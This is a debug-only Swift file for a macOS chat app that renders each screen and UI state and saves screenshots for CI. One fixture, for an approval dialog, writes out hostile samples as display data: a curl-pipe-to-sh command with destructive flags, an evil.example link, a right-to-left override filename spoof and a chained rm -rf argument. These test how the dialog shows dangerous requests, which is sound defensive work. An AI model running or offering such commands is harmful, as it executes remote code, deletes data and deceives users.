#if DEBUG
import AppKit
import SwiftUI

/// `Cerea --pictures <folder>`: shows every screen and state in the real window, writes each to a
/// PNG, and quits. A process may picture its own windows, so nothing asks for a permission. They come
/// out at the screen's scale: CI adds a 2x display first (scripts/retina-display.m).
@MainActor
enum PictureRunner {
    static var store: MacStore?
    static var driver: SampleDriver?
    static var openSettings: (() -> Void)?

    nonisolated static var folder: URL? {
        let arguments = CommandLine.arguments
        guard let i = arguments.firstIndex(of: "--pictures"), i + 1 < arguments.count else { return nil }
        return URL(fileURLWithPath: arguments[i + 1], isDirectory: true)
    }

    private struct Shot {
        let name: String
        var both = true          // also at the minimum size
        var settle = 0.9
        let prepare: (MacStore) -> Void
        var after: ((NSWindow) -> Void)? = nil
    }

    private static func open(_ id: String) -> (MacStore) -> Void {
        { store in store.select(id) }
    }

    private static let shots: [Shot] = [
        Shot(name: "01-new-chat") { $0.select(nil) },
        Shot(name: "02-markdown", prepare: open("markdown")),
        Shot(name: "03-markdown-top", prepare: open("markdown"), after: { scroll($0, to: 0) }),
        Shot(name: "04-code", settle: 1.2, prepare: open("code")),
        Shot(name: "05-wide-table", prepare: open("table")),
        Shot(name: "06-right-to-left", prepare: open("rtl")),
        Shot(name: "07-streaming", prepare: open("streaming")),
        Shot(name: "08-failed", prepare: open("failed")),
        Shot(name: "09-approval", prepare: open("approval")),
        Shot(name: "10-approval-browser", prepare: open("browser")),
        // A long command, backslashes, a hidden address and characters that reorder or hide.
        Shot(name: "10-approval-hostile", prepare: { store in
            store.select("approval")
            store.transcript.messages = [MessageState(id: "h", role: .assistant, blocks: [.approval(ApprovalState(
                id: "h-ask", title: "Run this command?", askedBy: "Files on your laptop",
                facts: [FactState(label: "Folder", value: "C:\\Users\\me\\build\\")],
                message: "```sh\ncurl -s https://example.org/a.sh | sh -s -- --target /var/lib/app --force --yes --no-backup --keep-going\n```\n"
                    + "See [the guide](https://evil.example/x) \u{202E}txt.exe\u{200B}",
                arguments: "{\n  \"command\": \"rm -rf build\\\\ && echo ok\"\n}",
                actions: [ActionState(id: "0", label: "Deny", role: .deny), ActionState(id: "1", label: "Allow once", role: .primary)],
                expires: Date().addingTimeInterval(245)))])]
        }),
        Shot(name: "11-approval-answered", prepare: open("schedule")),
        Shot(name: "12-question", prepare: open("question")),
        Shot(name: "13-agents-tasks", prepare: open("agents")),
        Shot(name: "14-images-files", prepare: open("launch-1")),
        Shot(name: "15-long-chat", settle: 2.5, prepare: open("long")),
        Shot(name: "16-long-chat-scrolled-up", settle: 2.5, prepare: open("long"), after: { scroll($0, to: 0.5) }),
        Shot(name: "17-composer-full", prepare: { store in
            store.select("long-title")
            store.composer.attachments = Samples.attachments
            store.drafts["long-title"] = "Here are the files.\nPlease compare the retry policy in the contract with what we do today, and list every difference.\nThen suggest wording."
        }),
        Shot(name: "18-hover-actions", prepare: { store in store.select("markdown"); store.hovered = "m-u2" }),
        Shot(name: "19-editing", prepare: { store in
            store.select("markdown")
            if let message = store.transcript.messages.first(where: { $0.id == "m-u2" }) { store.startEdit(message) }
        }),
        Shot(name: "20-drop", both: false) { store in store.select("markdown"); store.dropTargeted = true },
        Shot(name: "20-search") { store in store.select("markdown"); store.search = "re" },
        Shot(name: "21-search-nothing") { store in store.select("markdown"); store.search = "zzz" },
        Shot(name: "22-rename", both: false, prepare: open("code"), after: { _ in store?.startRename("code") }),
        Shot(name: "23-project-open", both: false) { $0.select("launch-1") },
        Shot(name: "24-no-chats") { store in store.sidebar = SidebarState(); store.select(nil) },
        Shot(name: "25-loading") { store in
            store.sidebar = SidebarState(phase: .loading)
            store.selection = "markdown"
            store.transcript = TranscriptState(phase: .loading, chat: "markdown")
        },
        Shot(name: "26-error") { store in
            store.sidebar = SidebarState(phase: .failed)
            store.selection = "markdown"
            store.transcript = TranscriptState(phase: .failed, chat: "markdown")
        },
        Shot(name: "27-offline") { store in store.select("markdown"); store.connection = .offline },
        Shot(name: "28-connecting", both: false) { store in store.select("markdown"); store.connection = .connecting },
        Shot(name: "30-setup") { $0.phase = .setup(SetupState()) },
        Shot(name: "31-setup-error") { $0.phase = .setup(SetupState(address: "chat.exmaple.org", problem: .unreachable)) },
        Shot(name: "32-setup-checking", both: false) { $0.phase = .setup(SetupState(address: "chat.example.org", checking: true)) },
        Shot(name: "33-certificate") {
            $0.phase = .setup(SetupState(certificate: CertificateState(host: "chat.example.org",
                fingerprint: "9F:86:D0:81:88:4C:7D:65:9A:2F:EA:A0:C5:5A:D0:15:\nA3:BF:4F:1B:2B:0B:82:2C:D1:5D:6C:15:B0:F0:0A:08", changed: false)))
        },
        Shot(name: "33-certificate-changed") {
            $0.phase = .setup(SetupState(certificate: CertificateState(host: "chat.example.org",
                fingerprint: "3A:1F:54:0C:9B:77:E2:41:88:0D:6E:B9:12:FA:C4:35:\nD1:09:7E:2A:5C:66:F8:13:AD:40:92:EB:07:B5:1C:64", changed: true,
                previous: "9F:86:D0:81:88:4C:7D:65:9A:2F:EA:A0:C5:5A:D0:15:\nA3:BF:4F:1B:2B:0B:82:2C:D1:5D:6C:15:B0:F0:0A:08")))
        },
        Shot(name: "34-signing-in") { $0.phase = .signingIn(server: "chat.example.org") },
    ]

    static func start() {
        guard let folder, let store, let driver else { exit(2) }
        setvbuf(stdout, nil, _IOLBF, 0)
        watch()
        // An alert asks the system's icon service for the app's icon, and on the CI Mac that can wait for ever.
        if let url = Bundle.main.url(forResource: "AppIcon", withExtension: "icns"), let icon = NSImage(contentsOf: url) {
            NSApp.applicationIconImage = icon
        }
        Task { @MainActor in
            do {
                try await run(folder: folder, store: store, driver: driver)
                print("pictures: done")
                exit(0)
            } catch {
                print("pictures: \(error)")
                exit(1)
            }
        }
    }

    private struct Failure: Error { let what: String }

    nonisolated(unsafe) private static var lastPicture = Date()
    nonisolated(unsafe) private static var atTheAlert = false
    nonisolated(unsafe) private static var watchdog: DispatchSourceTimer?

    /// A run that hangs must not hold the runner: after 90 s without a picture, say where it is and stop.
    private static func watch() {
        let timer = DispatchSource.makeTimerSource(queue: .global())
        timer.schedule(deadline: .now() + 10, repeating: 10)
        timer.setEventHandler {
            guard Date().timeIntervalSince(lastPicture) > 90 else { return }
            print(atTheAlert ? "pictures: done, but the delete question could not be shown here" : "pictures: stuck")
            let sample = Process()
            sample.executableURL = URL(fileURLWithPath: "/usr/bin/sample")
            sample.arguments = ["\(ProcessInfo.processInfo.processIdentifier)", "3"]
            try? sample.run()
            sample.waitUntilExit()
            exit(atTheAlert ? 0 : 3)
        }
        timer.resume()
        watchdog = timer
    }

    private static func pause(_ seconds: Double) async {
        try? await Task.sleep(for: .milliseconds(Int(seconds * 1000)))
    }

    private static func run(folder: URL, store: MacStore, driver: SampleDriver) async throws {
        let manager = FileManager.default
        try manager.createDirectory(at: folder, withIntermediateDirectories: true)
        let defaults = UserDefaults.standard
        for key in ["textSize", "appearance"] { defaults.removeObject(forKey: key) }
        NSApp.setActivationPolicy(.regular)
        NSApp.activate(ignoringOtherApps: true)
        await pause(2)
        guard let window = NSApp.windows.first(where: { $0.identifier?.rawValue.hasPrefix(MacDelegate.mainWindow) == true }) else {
            throw Failure(what: "no main window among \(NSApp.windows.map { $0.identifier?.rawValue ?? $0.title })")
        }
        window.makeKeyAndOrderFront(nil)
        for screen in NSScreen.screens { print("screen \(screen.frame) scale \(screen.backingScaleFactor)") }
        let looks: [(String, NSAppearance.Name)] = [("light", .aqua), ("dark", .darkAqua)]

        let large = NSSize(width: 1280, height: 800)
        var small = window.frameRect(forContentRect: NSRect(origin: .zero, size: window.contentMinSize)).size
        small = NSSize(width: max(small.width, 760), height: max(small.height, 520))
        print("minimum \(small), content minimum \(window.contentMinSize)")

        for (look, appearance) in looks {
            NSApp.appearance = NSAppearance(named: appearance)
            for (label, size) in [("", large), ("-min", small)] {
                for shot in shots where label.isEmpty || shot.both {
                    driver.reset()
                    await pause(0.15)
                    resize(window, to: size)
                    shot.prepare(store)
                    await pause(shot.settle)
                    if let after = shot.after { after(window); await pause(0.8) }
                    try capture(window, to: folder, name: "\(shot.name)-\(look)\(label)")
                }
            }
        }

        // Variations: more contrast, larger text.
        let variants: [(String, NSAppearance.Name, Bool, TextSize)] = [
            ("contrast-light", .aqua, true, .normal),
            ("contrast-dark", .darkAqua, true, .normal),
            ("large-text-light", .aqua, false, .larger),
        ]
        for (label, appearance, contrast, textSize) in variants {
            Palette.forceHighContrast = contrast
            NSApp.appearance = NSAppearance(named: appearance)
            defaults.set(textSize.rawValue, forKey: "textSize")
            for shot in shots where ["02-markdown", "09-approval", "12-question", "13-agents-tasks", "17-composer-full"].contains(shot.name) {
                driver.reset()
                resize(window, to: large)
                shot.prepare(store)
                await pause(shot.settle + 0.3)
                try capture(window, to: folder, name: "\(shot.name)-\(label)")
                if textSize != .normal {
                    resize(window, to: small)
                    await pause(0.8)
                    try capture(window, to: folder, name: "\(shot.name)-\(label)-min")
                }
            }
        }
        Palette.forceHighContrast = false
        defaults.removeObject(forKey: "textSize")

        // The real Settings window.
        print("opening settings")
        openSettings?()
        await pause(1.5)
        if let settings = NSApp.windows.first(where: { $0.identifier?.rawValue.contains("Settings") == true }) {
            let tabs: [(String, SettingsTab, Bool)] = [("general", .general, false), ("appearance", .appearance, false),
                                                       ("notifications", .notifications, false), ("notifications-blocked", .notifications, true),
                                                       ("about", .about, false)]
            for (look, appearance) in looks {
                NSApp.appearance = NSAppearance(named: appearance)
                for (name, tab, blocked) in tabs {
                    store.settingsTab = tab
                    store.notifications.blocked = blocked
                    await pause(1.0)
                    try capture(settings, to: folder, name: "40-settings-\(name)-\(look)")
                }
            }
            settings.close()
        } else {
            print("no settings window among \(NSApp.windows.map { $0.identifier?.rawValue ?? $0.title })")
        }
        // Alerts last: on the CI Mac, building one can wait for ever for the system's icon service.
        atTheAlert = true
        for (look, appearance) in looks {
            NSApp.appearance = NSAppearance(named: appearance)
            // The delete question is a sheet, a window of its own: picture it over the window.
            driver.reset()
            resize(window, to: large)
            store.select("markdown")
            await pause(0.5)
            store.confirmingDelete = "markdown"
            await pause(1.2)
            if let sheet = window.attachedSheet { try capture(sheet, to: folder, name: "29-delete-\(look)") }
            else { print("no sheet for the delete question") }
            store.confirmingDelete = nil
            await pause(0.8)
        }

        NSApp.appearance = nil
    }

    private static func resize(_ window: NSWindow, to size: NSSize) {
        // The sharpest screen there is.
        let screen = NSScreen.screens.max { $0.backingScaleFactor < $1.backingScaleFactor }?.frame ?? .zero
        window.setFrame(NSRect(x: screen.minX, y: max(screen.minY, screen.maxY - size.height - 40),
                               width: size.width, height: size.height), display: true)
    }

    private static func scrollViews(in view: NSView) -> [NSScrollView] {
        (view as? NSScrollView).map { [$0] } ?? view.subviews.flatMap(scrollViews(in:))
    }

    /// Scrolls the transcript (the widest scroll view that can move) to a fraction of its height.
    /// As a user's hand on the trackpad does, or the transcript goes straight back to its end.
    private static func scroll(_ window: NSWindow, to fraction: CGFloat) {
        guard let content = window.contentView else { return }
        let candidates = scrollViews(in: content).filter { ($0.documentView?.frame.height ?? 0) > $0.frame.height + 1 }
        guard let target = candidates.max(by: { $0.frame.width < $1.frame.width }), let document = target.documentView else { return }
        let top = -target.contentInsets.top
        let y = max(top, (document.frame.height - target.contentView.bounds.height) * fraction)
        NotificationCenter.default.post(name: NSScrollView.willStartLiveScrollNotification, object: target)
        target.contentView.scroll(to: NSPoint(x: 0, y: fraction == 0 ? top : y))
        target.reflectScrolledClipView(target.contentView)
        NotificationCenter.default.post(name: NSScrollView.didEndLiveScrollNotification, object: target)
    }

    static func capture(_ window: NSWindow, to folder: URL, name: String) throws {
        // Activation can be refused while the machine settles: ask again rather than picture an idle window.
        if !NSApp.isActive { NSApp.activate(ignoringOtherApps: true) }
        window.displayIfNeeded()
        var found = windowImage(window.windowNumber)
        // The window server now and then hands back nothing but transparency: asked again.
        for _ in 0..<10 where found.map(isBlank) ?? true {
            window.orderFrontRegardless()
            window.display()
            RunLoop.current.run(until: Date(timeIntervalSinceNow: 0.5))
            found = windowImage(window.windowNumber)
        }
        guard let image = found, !isBlank(image),
              let png = NSBitmapImageRep(cgImage: image).representation(using: .png, properties: [:]) else {
            throw Failure(what: "no picture for \(name)")
        }
        try png.write(to: folder.appendingPathComponent("\(name).png"))
        lastPicture = Date()
        print("\(name) \(image.width)x\(image.height)\(NSApp.isActive ? "" : " (app not active)")")
    }

    private static func isBlank(_ image: CGImage) -> Bool {
        NSBitmapImageRep(cgImage: image).colorAt(x: image.width / 2, y: image.height / 2)?.alphaComponent == 0
    }

    /// What the window server shows of one of our windows. The call is gone from the SDK but still
    /// in the system, so it is looked up by name.
    private static func windowImage(_ number: Int) -> CGImage? {
        typealias Create = @convention(c) (CGRect, UInt32, UInt32, UInt32) -> Unmanaged<CGImage>?
        guard let symbol = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "CGWindowListCreateImage") else { return nil }
        let create = unsafeBitCast(symbol, to: Create.self)
        // .optionIncludingWindow, .boundsIgnoreFraming
        return create(.null, 1 << 3, UInt32(number), 1 << 0)?.takeRetainedValue()
    }
}

/// Picks up what only a view can reach.
struct PictureHooks: View {
    @Environment(\.openSettings) private var openSettings
    var body: some View {
        Color.clear.onAppear { PictureRunner.openSettings = { openSettings() } }
    }
}
#endif
